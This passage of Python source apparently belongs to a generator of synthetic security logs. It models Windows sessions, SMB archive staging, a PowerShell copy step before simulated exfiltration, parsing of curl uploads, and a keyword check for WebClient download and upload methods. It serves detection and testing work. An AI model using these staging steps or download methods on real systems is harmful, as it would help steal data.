                f"process_time={process_time.isoformat()}, deadline={ensure_utc(time).isoformat()}"
            )
        record_process = getattr(self.activity_generator, "_record_user_process", None)
        if callable(record_process):
            record_process(system, actor, pid, process_name)
        self._record_last_storyline_process(system, pid, process_name, command_line)
        return pid, process_name, True, time, parent_pid

    def _remember_storyline_type9_smb_completion(
        self,
        *,
        system: System,
        local_actor: User,
        outbound_actor: User,
        logon_id: str,
        parent_pid: int,
        completed_at: datetime,
        process_pid: int,
    ) -> None:
        """Advance the exact Type 9 controller after one synchronous SMB command."""

        ready_at = ensure_utc(completed_at) + timedelta(
            milliseconds=(
                180
                + _stable_seed(
                    f"storyline_type9_smb_ready:{system.hostname}:{logon_id}:"
                    f"{parent_pid}:{process_pid}:{completed_at.isoformat()}"
                )
                % 721
            )
        )
        if not hasattr(self, "_storyline_shell_available_at"):
            self._storyline_shell_available_at: dict[tuple[str, str], datetime] = {}
        for username in {local_actor.username, outbound_actor.username}:
            actor_key = (system.hostname, username)
            self._storyline_shell_available_at[actor_key] = max(
                ready_at,
                self._storyline_shell_available_at.get(actor_key, ready_at),
            )

    @staticmethod
    def _storyline_local_file_key(system: System, path: str) -> tuple[str, str]:
        """Return one platform-aware key for a storyline-local file placement."""

        normalized = path.replace("/", "\\") if _get_os_category(system.os) == "windows" else path
        if _get_os_category(system.os) == "windows":
            normalized = normalized.casefold()
        return system.hostname.casefold(), normalized

    def _remember_storyline_file_available(
        self,
        *,
        system: System,
        path: str,
        available_at: datetime,
        source_file: CompiledStorageFile | None = None,
    ) -> None:
        """Record when a canonical transfer first makes a local path consumable."""

        if not hasattr(self, "_storyline_file_available_at"):
            self._storyline_file_available_at: dict[tuple[str, str], datetime] = {}
        key = self._storyline_local_file_key(system, path)
        current = self._storyline_file_available_at.get(key)
        if current is None or available_at < current:
            self._storyline_file_available_at[key] = ensure_utc(available_at)
        if source_file is not None:
            if not hasattr(self, "_storyline_file_source_overrides"):
                self._storyline_file_source_overrides: dict[
                    tuple[str, str], CompiledStorageFile
                ] = {}
            self._storyline_file_source_overrides[key] = source_file

    def _storyline_smb_source_override(
        self,
        *,
        system: System,
        spec: Any,
    ) -> CompiledStorageFile | None:
        """Return exact retained local-file truth for a dependent SMB upload."""

        source = getattr(spec, "source", None)
        if not isinstance(source, SmbClientLocation) or not source.path:
            return None
        return getattr(self, "_storyline_file_source_overrides", {}).get(
            self._storyline_local_file_key(system, source.path)
        )

    def _storyline_smb_file_ready_time(
        self,
        *,
        system: System,
        spec: Any,
        requested_at: datetime,
        rng: random.Random,
    ) -> datetime:
        """Delay a local-file SMB upload until its canonical source exists."""

        source = getattr(spec, "source", None)
        if not isinstance(source, SmbClientLocation) or not source.path:
            return requested_at
        available_at = getattr(self, "_storyline_file_available_at", {}).get(
            self._storyline_local_file_key(system, source.path)
        )
        if available_at is None or requested_at > available_at:
            return requested_at
        return available_at + timedelta(milliseconds=rng.randint(1_200, 2_000))

    def _storyline_local_process_actor_for_logon(
        self,
        actor: User,
        system: System,
        logon_id: str,
    ) -> User:
        """Return the immutable local token owner for a Windows process session."""

        session = self.state_manager.get_session(logon_id)
        if (
            _get_os_category(system.os) != "windows"
            or session is None
            or session.logon_type != 9
            or session.username.casefold() == actor.username.casefold()
        ):
            return actor
        users = {
            candidate.username.casefold(): candidate
            for candidate in self.scenario.environment.users
        }
        local_actor = users.get(session.username.casefold())
        if local_actor is None:
            raise StateError(
                "NewCredentials process ownership requires declared local caller "
                f"{session.username!r} on {system.hostname}"
            )
        return local_actor

    def _ensure_storyline_session_end_pairs(self) -> None:
        """Pair explicit logoffs with the latest preceding durable session intent."""
        if hasattr(self, "_storyline_start_to_logoff"):
            return
        pending: dict[tuple[str, str], list[str]] = {}
        client_rdp_starts: dict[str, tuple[str, str]] = {}
        start_to_logoff: dict[str, str] = {}
        logoff_plans: dict[str, SessionEndPlan] = {}
        scenario = getattr(self, "scenario", None)
        systems = {
            system.hostname: system
            for system in getattr(getattr(scenario, "environment", None), "systems", ())
        }
        for storyline_event in getattr(scenario, "storyline", []):
            if not all(
                hasattr(storyline_event, field)
                for field in ("actor", "system", "id", "time", "events")
            ):
                continue
            key = (storyline_event.actor, storyline_event.system)
            for spec_index, spec in enumerate(storyline_event.events):
                spec_id = f"{storyline_event.id}:{spec_index}"
                if spec.type in {"ssh_session", "rdp_session", "logon"}:
                    pending.setdefault(key, []).append(spec_id)
                    system = systems.get(storyline_event.system)
                    source_ip = str(getattr(spec, "source_ip", "") or "").casefold()
                    is_remote_rdp = spec.type == "rdp_session" or (
                        spec.type == "logon" and getattr(spec, "logon_type", None) == 10
                    )
                    if (
                        is_remote_rdp
                        and system is not None
                        and _get_os_category(system.os) == "windows"
                        and (system.type or "workstation").casefold()
                        not in {"server", "domain_controller"}
                        and source_ip not in {"", "-", system.ip.casefold()}
                    ):
                        client_rdp_starts[spec_id] = (
                            storyline_event.system.casefold(),
                            source_ip,
                        )
                elif spec.type == "logoff" and pending.get(key):
                    start_id = pending[key].pop()
                    matched_start_ids = [start_id]
                    client_rdp_key = client_rdp_starts.get(start_id)
                    if client_rdp_key is not None:
                        for pending_key, pending_ids in pending.items():
                            duplicate_ids = [
                                candidate_id
                                for candidate_id in pending_ids
                                if client_rdp_starts.get(candidate_id) == client_rdp_key
                            ]
                            if duplicate_ids:
                                pending[pending_key] = [
                                    candidate_id
                                    for candidate_id in pending_ids
                                    if candidate_id not in duplicate_ids
                                ]
                                matched_start_ids.extend(duplicate_ids)
                    for matched_start_id in matched_start_ids:
                        start_to_logoff[matched_start_id] = spec_id
                    end_time = self._parse_storyline_time(storyline_event.time)
                    if end_time.tzinfo is None:
                        end_time = end_time.replace(tzinfo=UTC)
                    logoff_plans[spec_id] = SessionEndPlan(
                        canonical_end=end_time.astimezone(UTC),
                        authority="explicit_storyline",
                        storyline_event_id=storyline_event.id,
                    )
        self._storyline_start_to_logoff = start_to_logoff
        self._storyline_session_end_plans = logoff_plans
        self._storyline_logoff_to_logon: dict[str, str] = {}

    def _session_end_plan_for_current_start(self) -> SessionEndPlan | None:
        """Return the explicit end paired with the current session-start spec."""
        self._ensure_storyline_session_end_pairs()
        spec_id = getattr(self, "_current_storyline_spec_id", "")
        logoff_id = self._storyline_start_to_logoff.get(spec_id)
        return self._storyline_session_end_plans.get(logoff_id or "")

    def _authored_rdp_session_end_plan(self) -> SessionEndPlan | None:
        """Return the explicit RDP end or one action-owned scenario fence."""

        explicit = self._session_end_plan_for_current_start()
        if explicit is not None:
            return explicit
        scenario_end = getattr(self, "end_time", None)
        if not isinstance(scenario_end, datetime):
            return None
        return SessionEndPlan(
            canonical_end=ensure_utc(scenario_end),
            authority="action_bundle",
        )

    def _session_end_plan_for_current_logoff(self) -> tuple[str, SessionEndPlan] | None:
        """Return the exact session and close plan paired with the current logoff."""
        self._ensure_storyline_session_end_pairs()
        spec_id = getattr(self, "_current_storyline_spec_id", "")
        plan = self._storyline_session_end_plans.get(spec_id)
        logon_id = self._storyline_logoff_to_logon.get(spec_id)
        if plan is None or logon_id is None:
            return None
        return logon_id, plan

    def _resolve_storyline_process_logon_id(
        self,
        actor: User,
        system: System,
        time: datetime,
        rng: random.Random,
    ) -> str | None:
        """Resolve process session ownership for typed events and command spills."""
        if not hasattr(self, "world_planner"):
            sessions = self.state_manager.get_sessions_for_user(actor.username)
            target_session = max(
                (s for s in sessions if s.system == system.hostname),
                key=lambda session: session.start_time,
                default=None,
            )
            if target_session is not None:
                return target_session.logon_id
            logon_time = time - timedelta(seconds=rng.uniform(0.5, 2.0))
            logon_id = self.activity_generator.generate_logon(
                actor, system, logon_time, logon_type=3
            )
            self._record_storyline_logon(actor, system, logon_id)
            return logon_id

        from evidenceforge.validation.schema import BUILTIN_ACCOUNTS

        os_category = _get_os_category(system.os)
        service_accounts = set(self.scenario.environment.service_accounts)
        is_local_account = actor.username in BUILTIN_ACCOUNTS or actor.username in service_accounts
        if os_category == "macos" and actor.username == "root":
            # A modeled launchd/root process has no implicit authentication event.
            # Its process credentials and POSIX ownership are resolved by State.
            return ""
        is_interactive_linux_root = os_category == "linux" and actor.username == "root"
        if is_local_account and not is_interactive_linux_root:
            linux_daemon_users = {"apache", "www-data", "nginx", "httpd", "tomcat"}
            if os_category == "linux" and actor.username.lower() in linux_daemon_users:
                return ""
            sessions = self.state_manager.get_sessions_for_user_at(actor.username, time)
            target_session = max(
                (s for s in sessions if s.system == system.hostname),
                key=lambda session: session.start_time,
                default=None,
            )
            if target_session is not None:
                return target_session.logon_id
            logon_time = time - timedelta(seconds=rng.uniform(0.5, 2.0))
            return self.activity_generator.generate_service_logon(
                system=system,
                time=logon_time,
                service_account=actor.username,
            )

        logon_id = self._last_storyline_logon_for_actor_system(actor, system, at_time=time)
        if logon_id is not None:
            return logon_id

        required_until = self._next_storyline_logoff_time_for_actor_system(actor, system, time)
        session_kind = self._storyline_non_session_kind(actor, system, rng)
        target_session = self.world_planner.ensure_user_session(
            actor,
            system,
            time,
            rng,
            session_kind=session_kind,
            storyline_protected=True,
            required_until=required_until,
        )
        if target_session is None:
            return None
        self._record_storyline_logon(actor, system, target_session.logon_id)
        return target_session.logon_id

    def _resolve_storyline_process_spill_logon_id(
        self,
        actor: User,
        system: System,
        time: datetime,
        rng: random.Random,
    ) -> str | None:
        """Forward the existing spill entrypoint to shared session resolution."""
        return self._resolve_storyline_process_logon_id(actor, system, time, rng)

    def _storyline_non_session_kind(
        self,
        actor: User,
        system: System,
        rng: random.Random,
    ) -> str:
        """Keep non-session authored activity from implicitly creating RDP."""

        plan = self.world_model.plan_session(
            user=actor,
            target_system=system,
            rng=rng,
        )
        if _get_os_category(system.os) == "windows" and plan.session_kind == "rdp":
            return "interactive"
        return plan.session_kind

    def _select_web_server_for_spillage(
        self, actor_system: System, requested_scheme: str | None
    ) -> tuple[System | None, str | None]:
        """Pick the destination web server for an http_* spillage surface.

        The credential rides in an outbound request from the actor's host and is
        recorded by the destination web server's access log, so a web_server-role
        host must exist. Prefer a server other than the actor's own host (a real
        outbound request), deterministic by hostname; fall back to the actor's
        host only if it is the sole compatible web server. Returns None when
        there is none (the validator flags this before generation).
        """
        from evidenceforge.generation.spillage import choose_web_spillage_scheme

        candidates = [
            (system, scheme)
            for system in self.scenario.environment.systems
            if (scheme := choose_web_spillage_scheme(system, requested_scheme)) is not None
        ]
        if not candidates:
            return None, None
        others = [
            (system, scheme)
            for system, scheme in candidates
            if system.hostname != actor_system.hostname
        ]
        pool = others or candidates
        if requested_scheme is None:
            https_pool = [(system, scheme) for system, scheme in pool if scheme == "https"]
            if https_pool:
                pool = https_pool
        return sorted(pool, key=lambda candidate: candidate[0].hostname)[0]

    def _last_storyline_logon_source_for_actor_system(
        self,
        actor: User,
        system: System,
        at_time: datetime | None = None,
    ) -> str | None:
        """Return the latest storyline network-logon source for this actor/host."""
        logon_id = self._last_storyline_logon_for_actor_system(actor, system, at_time=at_time)
        if logon_id is None:
            return None
        by_logon = getattr(self, "_storyline_logon_source_by_id", {})
        if logon_id in by_logon:
            return by_logon[logon_id]
        sources = getattr(self, "_last_storyline_logon_source_by_actor_system", {})
        return sources.get((actor.username, system.hostname))

    def _next_storyline_logoff_time_for_actor_system(
        self,
        actor: User,
        system: System,
        after_time: datetime,
    ) -> datetime | None:
        """Return the next planned storyline logoff for this actor and host."""
        future_logoffs: list[datetime] = []
        after_time = after_time.replace(tzinfo=UTC) if after_time.tzinfo is None else after_time
        after_time = after_time.astimezone(UTC)
        for storyline_event in self.scenario.storyline:
            if storyline_event.actor != actor.username or storyline_event.system != system.hostname:
                continue
            event_time = self._parse_storyline_time(storyline_event.time)
            event_time = event_time.replace(tzinfo=UTC) if event_time.tzinfo is None else event_time
            event_time = event_time.astimezone(UTC)
            if event_time <= after_time:
                continue
            if any(spec.type == "logoff" for spec in storyline_event.events):
                future_logoffs.append(event_time)
        return min(future_logoffs) if future_logoffs else None

    def _storyline_ssh_required_until(
        self,
        group: StorylineEvent,
        event_time: datetime,
        cadence_offsets: Sequence[float],
        event_index: int,
    ) -> datetime | None:
        """Reserve the SSH transport through explicitly referenced later children."""
        following = group.events[event_index + 1 :]
        required = _storyline_session_required_until(
            event_time, cadence_offsets, event_index, following
        )
        refs = {
            spec.process_ref
            for spec in following
            if spec.type == "process" and spec.process_ref is not None
        }
        nominal = ensure_utc(self._parse_storyline_time(group.time))
        planner = StorylineTimingPlanner(self.activity_generator.timing_runtime)
        later_groups = sorted(
            (
                (ensure_utc(self._parse_storyline_time(candidate.time)), candidate)
                for candidate in self.scenario.storyline
                if candidate.id != group.id
                and candidate.actor.casefold() == group.actor.casefold()
                and candidate.system.casefold() == group.system.casefold()
            ),
            key=lambda item: item[0],
        )
        for group_time, candidate in later_groups:
            if group_time <= nominal:
                continue
            placed = planner.place_event(
                group_time, event_id=candidate.id, host=candidate.system, section="storyline"
            )
            for index, spec in enumerate(candidate.events):
                if spec.type in {"ssh_session", "rdp_session", "logon"}:
                    return required
                if spec.type != "process":
                    continue
                if spec.parent_ref is None and spec.process_ref is not None:
                    # An unqualified process on this actor and host inherits the
                    # live authored session and can become a later named parent.
                    refs.add(spec.process_ref)
                if spec.parent_ref not in refs:
                    continue
                spacing = candidate.event_spacing
                if spacing is not None and spacing.mode == "explicit_offsets":
                    child_offset = parse_duration(spacing.offsets[index])
                elif spacing is not None and spacing.mode == "automated":
                    child_offset = index * parse_duration(spacing.max_delay or "2s")
                elif spacing is not None and spacing.mode == "interval":
                    child_offset = (index + spacing.jitter) * parse_duration(
                        spacing.interval or "1s"
                    )
                else:
                    child_offset = timedelta(seconds=15 * index)
                lifetime = process_helpers._estimate_process_lifetime(
                    spec.process_name, spec.command_line or spec.process_name
                )
                child_end = (
                    placed
                    + child_offset
                    + timedelta(seconds=(lifetime[1] if lifetime is not None else 0.0) + 2.0)
                )
                required = max(required or child_end, child_end)
                if spec.process_ref is not None:
                    refs.add(spec.process_ref)
        return required

    @staticmethod
    def _extract_compress_archive_destination(command_line: str) -> str | None:
        """Extract a PowerShell Compress-Archive destination path."""
        if "compress-archive" not in command_line.lower():
            return None
        match = re.search(
            r"-DestinationPath\s+(?:\"([^\"]+)\"|'([^']+)'|([^\s;]+))",
            command_line,
            re.IGNORECASE,
        )
        if not match:
            return None
        destination = next(group for group in match.groups() if group)
        destination = destination.strip().strip("\"'").rstrip(");,")
        return destination or None

    @staticmethod
    def _smb_filename_for_staged_archive(system: System, archive_path: str) -> str:
        """Return a Zeek files.log filename for a staged archive read over SMB."""
        if archive_path.startswith("\\\\"):
            return archive_path
        drive_match = re.match(r"^([A-Za-z]):[\\/](.+)$", archive_path)
        if drive_match:
            drive = drive_match.group(1).upper()
            rest = drive_match.group(2).replace("/", "\\")
            return f"\\\\{system.hostname}\\{drive}$\\{rest}"
        normalized = archive_path.replace("/", "\\")
        normalized = normalized.lstrip("\\")
        return f"\\\\{system.hostname}\\{normalized}"

    @staticmethod
    def _local_staging_path_for_archive(
        actor: User,
        source_system: System,
        archive_path: str,
    ) -> str:
        """Return the upload-host path that a browser reads after SMB staging."""

        basename = re.split(r"[\\/]+", archive_path.rstrip("\\/"))[-1] or "staged_archive.zip"
        if _get_os_category(source_system.os) == "windows":
            return rf"C:\Users\{actor.username}\AppData\Local\Temp\{basename}"
        home = "/root" if actor.username == "root" else f"/home/{actor.username}"
        return f"{home}/.cache/{basename}"

    def _storyline_logon_for_process_owner(
        self,
        actor: User,
        system: System,
        pid: int,
        at_time: datetime,
    ) -> str:
        """Return a reasonable logon ID for a storyline process on a source host."""

        running = self.state_manager.get_process(system.hostname, pid) if pid > 0 else None
        running_logon_id = getattr(running, "logon_id", "") if running is not None else ""
        if running_logon_id:
            return running_logon_id
        logon_id = self._last_storyline_logon_for_actor_system(actor, system, at_time=at_time)
        if logon_id:
            return logon_id
        sessions = self.state_manager.get_sessions_for_user_at(actor.username, at_time)
        for session in sessions:
            if getattr(session, "system", "") == system.hostname:
                return session.logon_id
        return "0x3e7"

    def _staged_archive_copy_process(
        self,
        *,
        actor: User,
        source_system: System | None,
        source_pid: int,
        logon_id: str,
        archive_smb_path: str,
        local_staging_path: str,
        exfil_time: datetime,
        rng: random.Random,
    ) -> tuple[int, str, str, str, bool]:
        """Create a short-lived copy process that stages the archive locally."""

        if source_system is None or _get_os_category(source_system.os) != "windows":
            return source_pid, "", "", "", False
        process_name = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        command_line = (
            "powershell.exe -NoProfile -Command "
            f"\"Copy-Item -LiteralPath '{archive_smb_path}' "
            f"-Destination '{local_staging_path}' -Force\""
        )
        process_time = exfil_time - timedelta(
            minutes=rng.randint(5, 8),
            seconds=rng.randint(5, 55),
        )
        parent_resolver = getattr(self.activity_generator, "_resolve_parent", None)
        parent_pid = 4
        if callable(parent_resolver):
            parent_pid = parent_resolver(
                source_system,
                actor,
                process_time,
                logon_id,
                process_name,
            )
        pid = self.activity_generator.generate_process(
            user=actor,
            system=source_system,
            time=process_time,
            logon_id=logon_id,
            process_name=process_name,
            command_line=command_line,
            parent_pid=parent_pid,
            from_storyline=True,
            suppress_command_file_effect=True,
            allow_existing_browser_reuse=False,
            allow_browser_launch_spacing=False,
        )
        return pid, process_name, command_line, logon_id, True

    def _record_storyline_staged_archive(
        self,
        *,
        actor: User,
        system: System,
        archive_path: str,
        source_ip: str,
        staged_at: datetime,
    ) -> None:
        """Remember an archive staged on a server by a remote source host."""
        if not source_ip or not archive_path:
            return
        if not hasattr(self, "_storyline_staged_archives"):
            self._storyline_staged_archives: list[SimpleNamespace] = []
        self._storyline_staged_archives.append(
            SimpleNamespace(
                actor=actor,
                staging_host=system.hostname,
                staging_ip=system.ip,
                source_ip=source_ip,
                archive_path=archive_path,
                smb_filename=self._smb_filename_for_staged_archive(system, archive_path),
                staged_at=staged_at,
                consumed=False,
            )
        )

    def _matching_storyline_staged_archive_for_exfil(
        self,
        *,
        source_ip: str,
        exfil_time: datetime,
    ) -> SimpleNamespace | None:
        """Find the most recent unconsumed staged archive for this exfil source."""
        archives = getattr(self, "_storyline_staged_archives", [])
        horizon = timedelta(hours=6)
        candidates = [
            archive
            for archive in archives
            if not archive.consumed
            and archive.staged_at <= exfil_time
            and exfil_time - archive.staged_at <= horizon
        ]
        if not candidates:
            return None
        exact_source = [archive for archive in candidates if archive.source_ip == source_ip]
        return max(exact_source or candidates, key=lambda archive: archive.staged_at)

    @staticmethod
    def _windows_browser_process_for_user_agent(user_agent: str) -> str:
        """Return a Windows browser image that matches an authored browser User-Agent."""
        ua = (user_agent or "").lower()
        if "firefox/" in ua:
            return r"C:\Program Files\Mozilla Firefox\firefox.exe"
        if "edg/" in ua or "edge/" in ua:
            return r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
        if "chrome/" in ua and "google update" not in ua:
            return r"C:\Program Files\Google\Chrome\Application\chrome.exe"
        return ""

    @staticmethod
    def _windows_browser_command_line(process_name: str, destination: str) -> str:
        """Return a browser launch command line matching the selected image."""
        exe = process_name.rsplit("\\", 1)[-1].lower()
        if exe == "firefox.exe":
            return f'"{process_name}" -osint -url "{destination}"'
        if exe == "msedge.exe":
            return f'"{process_name}" --single-argument "{destination}"'
        return f'"{process_name}" --profile-directory=Default --new-window "{destination}"'

    @staticmethod
    def _storyline_http_user_agent_for_process(
        *,
        system: System | None,
        process_image: str | None,
        command_line: str,
        rng: random.Random,
    ) -> str:
        """Return a source-native HTTP User-Agent for an upload owner process."""
        image = process_image or ""
        exe = image.rsplit("\\", 1)[-1].rsplit("/", 1)[-1].lower()
        command = command_line.lower()
        if exe in {"curl", "curl.exe"} or command.startswith("curl "):
            return "curl/7.88.1"
        if exe in {"wget", "wget.exe"} or command.startswith("wget "):
            return "Wget/1.21.3"
        if "python" in exe and "requests" in command:
            return "python-requests/2.31.0"

        from evidenceforge.generation.activity.proxy_user_agents import (
            browser_user_agent_for_process,
        )

        return browser_user_agent_for_process(rng, system, image)

    @staticmethod
    def _storyline_http_user_agent_for_command(
        *,
        system: System | None,
        process_image: str | None,
        command_line: str,
        rng: random.Random,
    ) -> str:
        """Return source-native HTTP User-Agent metadata for command-derived HTTP."""
        user_agent, _ = StorylineMixin._storyline_http_user_agent_metadata_for_command(
            system=system,
            process_image=process_image,
            command_line=command_line,
            rng=rng,
        )
        return user_agent

    @staticmethod
    def _storyline_http_user_agent_metadata_for_command(
        *,
        system: System | None,
        process_image: str | None,
        command_line: str,
        rng: random.Random,
    ) -> tuple[str, bool]:
        """Return User-Agent and whether its absence is source-native-known."""
        explicit_user_agent = StorylineMixin._explicit_http_user_agent_from_command(command_line)
        if explicit_user_agent is not None:
            return explicit_user_agent, False
        if StorylineMixin._command_uses_dotnet_webclient(command_line):
            return "", True
        if StorylineMixin._command_uses_powershell_web_cmdlet(command_line):
            return _POWERSHELL_WEB_CMDLET_USER_AGENT, False
        return (
            StorylineMixin._storyline_http_user_agent_for_process(
                system=system,
                process_image=process_image,
                command_line=command_line,
                rng=rng,
            ),
            False,
        )

    @staticmethod
    def _explicit_http_user_agent_from_command(command_line: str) -> str | None:
        """Extract an explicit User-Agent override from raw or decoded command text."""
        for text in StorylineMixin._http_url_search_texts(command_line):
            for pattern in _HTTP_USER_AGENT_OVERRIDE_PATTERNS:
                match = pattern.search(text)
                if match is None:
                    continue
                value = match.group("value").strip()
                if value:
                    return value
        return None

    @staticmethod
    def _http_request_entity_from_command(command_line: str, request_body_len: int) -> Any | None:
        """Resolve a curl upload's local and wire-visible entity metadata."""

        if not command_line or "curl" not in command_line.casefold() or request_body_len <= 0:
            return None
        try:
            windows_command = bool(re.search(r"(?:^|\s)[A-Za-z]:\\", command_line))
            tokens = shlex.split(command_line, posix=not windows_command)
        except ValueError:
            return None
        if any(
            token in {"-F", "--form", "--form-string"}
            or token.startswith(("--form=", "--form-string="))
            for token in tokens
        ):
            return None
        local_path = ""
        wire_filename = ""
        encoding = "raw"
        for index, token in enumerate(tokens):
            value = tokens[index + 1].strip("\"'") if index + 1 < len(tokens) else ""
            candidate = ""
            if token.startswith("--data-binary="):
                data_value = token.split("=", 1)[1].strip("\"'")
                candidate = data_value[1:] if data_value.startswith("@") else ""
            elif token == "--data-binary":
                candidate = value[1:] if value.startswith("@") else ""
            elif token.startswith("--upload-file="):
                candidate = token.split("=", 1)[1].strip("\"'")
            elif token in {"--upload-file", "-T"}:
                candidate = value
            if candidate:
                if candidate != "-":
                    local_path = candidate
                    break
            if token in {"-F", "--form"} and "@" in value:
                upload_value = value.split("@", 1)[1]
                local_path = upload_value.split(";", 1)[0]
                if local_path == "-":
                    local_path = ""
                    continue
                filename_match = re.search(r"(?:^|;)filename=([^;]+)", upload_value)
                wire_filename = (
                    filename_match.group(1).strip("\"'")
                    if filename_match is not None
                    else local_path.replace("\\", "/").rsplit("/", 1)[-1]
                )
                encoding = "multipart"
                break
        if not local_path:
            return None
        local_path = local_path.strip("\"'")
        local_filename = local_path.replace("\\", "/").rsplit("/", 1)[-1]
        explicit_content_type = ""
        for index, token in enumerate(tokens):
            if token not in {"-H", "--header"} or index + 1 >= len(tokens):
                continue
            header = tokens[index + 1].strip("\"'")
            if header.casefold().startswith("content-type:"):
                explicit_content_type = header.split(":", 1)[1].strip().split(";", 1)[0]
                break
        mime_type = explicit_content_type or infer_mime_type_from_path(
            local_path, "application/octet-stream"
        )
        from evidenceforge.events.contexts import HttpRequestEntityContext

        return HttpRequestEntityContext(
            size=request_body_len,
            mime_type=mime_type,
            content_identity=f"local-upload:{local_path}:{request_body_len}:{mime_type}",
            encoding=encoding,
            local_source_path=local_path,
            local_source_filename=local_filename,
            wire_filename=wire_filename,
        )

    def _http_multipart_source_sizes(
        self,
        spec: Any,
        *,
        source_ip: str,
        principal: str,
    ) -> dict[str, int]:
        """Resolve file sizes from exact canonical host/principal/path placements."""
        registry = getattr(getattr(self, "dispatcher", None), "local_artifact_registry", None)
        system = getattr(self.activity_generator, "_ip_to_system", {}).get(source_ip)
        if registry is None or system is None or spec is None:
            return {}
        from evidenceforge.models.http import HttpMultipartEntitySpec

        if isinstance(spec, dict):
            spec = HttpMultipartEntitySpec.model_validate(spec)
        sizes: dict[str, int] = {}
        for path in spec.local_source_paths():
            record = registry.resolve_record_for_execution_path(
                system.hostname, principal, path, _get_os_category(system.os)
            )
            if record is not None:
                sizes[path] = record.content.size_bytes
        return sizes

    @staticmethod
    def _http_request_multipart_from_command(
        command_line: str,
        request_body_len: int,
        *,
        stable_key: str = "curl-command",
    ) -> Any | None:
        """Resolve every curl form argument into one exact multipart request entity."""

        if not command_line or "curl" not in command_line.casefold() or request_body_len <= 0:
            return None
        try:
            windows_command = bool(re.search(r"(?:^|\s)[A-Za-z]:\\", command_line))
            tokens = shlex.split(command_line, posix=not windows_command)
        except ValueError:
            return None

        form_values: list[tuple[str, bool]] = []
        index = 0
        while index < len(tokens):
            token = tokens[index]
            value = ""
            literal = False
            if token in {"-F", "--form", "--form-string"}:
                if index + 1 >= len(tokens):
                    raise ValueError(f"curl {token} requires a form argument")
                value = tokens[index + 1]
                literal = token == "--form-string"
                index += 2
            elif token.startswith("--form="):
                value = token.split("=", 1)[1]
                index += 1
            elif token.startswith("--form-string="):
                value = token.split("=", 1)[1]
                literal = True
                index += 1
            elif token.startswith("-F") and len(token) > 2:
                value = token[2:]
                index += 1
            else:
                index += 1
                continue
            form_values.append((value, literal))
        if not form_values:
            return None

        from evidenceforge.generation.activity.http_multipart import (
            build_http_multipart_context,
        )
        from evidenceforge.models.http import HttpMultipartEntitySpec

        parts: list[dict[str, Any]] = []
        for raw_value, force_literal in form_values:
            if "=" not in raw_value:
                raise ValueError(f"curl form argument requires name=value: {raw_value!r}")
            name, form_value = raw_value.split("=", 1)
            if not name:
                raise ValueError("HTTP multipart form field names must not be empty")
            if force_literal:
                parts.append({"name": name, "value": form_value})
                continue

            segments = form_value.split(";")
            content = segments[0]
            modifiers: dict[str, str] = {}
            for segment in segments[1:]:
                if "=" not in segment:
                    continue
                key, modifier_value = segment.split("=", 1)
                modifiers[key.casefold()] = modifier_value.strip("\"'")
            if content.startswith(("@", "<")):
                file_mode = content[0]
                local_path = content[1:].strip("\"'")
                if not local_path or local_path == "-":
                    raise ValueError(
                        "curl multipart stdin requires an explicit authored multipart size"
                    )
                filename = modifiers.get("filename", "")
                if file_mode == "@" and not filename:
                    filename = local_path.replace("\\", "/").rsplit("/", 1)[-1]
                part: dict[str, Any] = {
                    "name": name,
                    "local_source_path": local_path,
                    "filename": filename or None,
                    "content_type": modifiers.get("type") or None,
                    "transfer_encoding": modifiers.get("encoder", "binary"),
                }
                parts.append({key: value for key, value in part.items() if value is not None})
            else:
                part = {
                    "name": name,
                    "value": content,
                    "content_type": modifiers.get("type") or None,
                    "transfer_encoding": modifiers.get("encoder", "binary"),
                }
                parts.append({key: value for key, value in part.items() if value is not None})

        spec = HttpMultipartEntitySpec.model_validate(
            {"media_type": "multipart/form-data", "parts": parts}
        )
        return build_http_multipart_context(
            spec,
            stable_key=stable_key,
            client_family="curl",
            asserted_body_len=request_body_len,
        )

    def _emit_http_upload_file_read(
        self,
        *,
        actor: User,
        system: System | None,
        pid: int,
        process_image: str,
        command_line: str,
        entity: Any,
        connection_time: datetime,
    ) -> None:
        """Emit endpoint evidence only when an HTTP body resolves to a local file."""

        if system is None or pid <= 0 or not entity.local_source_path:
            return
        from evidenceforge.events.base import OccurrenceBuilder
        from evidenceforge.events.contexts import AuthContext, FileContext, ProcessContext

        running = self.state_manager.get_process(system.hostname, pid)
        read_time = connection_time - timedelta(milliseconds=120)
        if running is not None:
            read_time = max(read_time, running.start_time + timedelta(milliseconds=1))
        local_username = running.username if running is not None else actor.username
        self.dispatcher.dispatch_builder(
            OccurrenceBuilder(
                timestamp=read_time,
                event_type="file_read",
                src_host=self.activity_generator._build_host_context(system),
                auth=AuthContext(username=local_username),
                process=ProcessContext(
                    pid=pid,
                    parent_pid=running.parent_pid if running is not None else 0,
                    image=process_image,
                    command_line=command_line,
                    username=local_username,
                    logon_id=running.logon_id if running is not None else "",
                    start_time=running.start_time if running is not None else None,
                ),
                file=FileContext(path=entity.local_source_path, action="read", pid=pid),
                storyline_origin=True,
            )
        )

    @staticmethod
    def _validate_multipart_command_agreement(authored: Any, command: Any) -> None:
        """Require an explicit multipart entity and correlated curl form to describe one body."""

        authored_parts = authored.leaf_parts()
        command_parts = command.leaf_parts()
        if len(authored_parts) != len(command_parts):
            raise ValueError(
                "explicit request_multipart and correlated curl form must have the same part count"
            )
        for index, (expected, observed) in enumerate(
            zip(authored_parts, command_parts, strict=True)
        ):
            if (
                expected.local_source_path != observed.local_source_path
                or expected.wire_filename != observed.wire_filename
            ):
                raise ValueError(
                    "explicit request_multipart disagrees with correlated curl form at part "
                    f"{index}"
                )

    def _emit_http_multipart_file_reads(
        self,
        *,
        actor: User,
        system: System | None,
        pid: int,
        process_image: str,
        command_line: str,
        multipart: Any,
        connection_time: datetime,
    ) -> None:
        """Emit ordered endpoint reads for multipart leaves backed by local files."""

        for index, part in enumerate(multipart.leaf_parts() if multipart is not None else ()):
            if not part.local_source_path:
                continue
            self._emit_http_upload_file_read(
                actor=actor,
                system=system,
                pid=pid,
                process_image=process_image,
                command_line=command_line,
                entity=part,
                connection_time=connection_time - timedelta(milliseconds=index),
            )

    @staticmethod
    def _command_uses_dotnet_webclient(command_line: str) -> bool:
        """Return true for raw System.Net.WebClient download commands."""
        for text in StorylineMixin._http_url_search_texts(command_line):
            lowered = text.lower()
            if "webclient" not in lowered:
                continue
            if any(
                token in lowered
                for token in (
                    ".downloadstring",
                    ".downloadfile",
                    ".openread",
                    ".uploaddata",
                    ".uploadfile",
                )
            ):
                return True
        return False

    @staticmethod
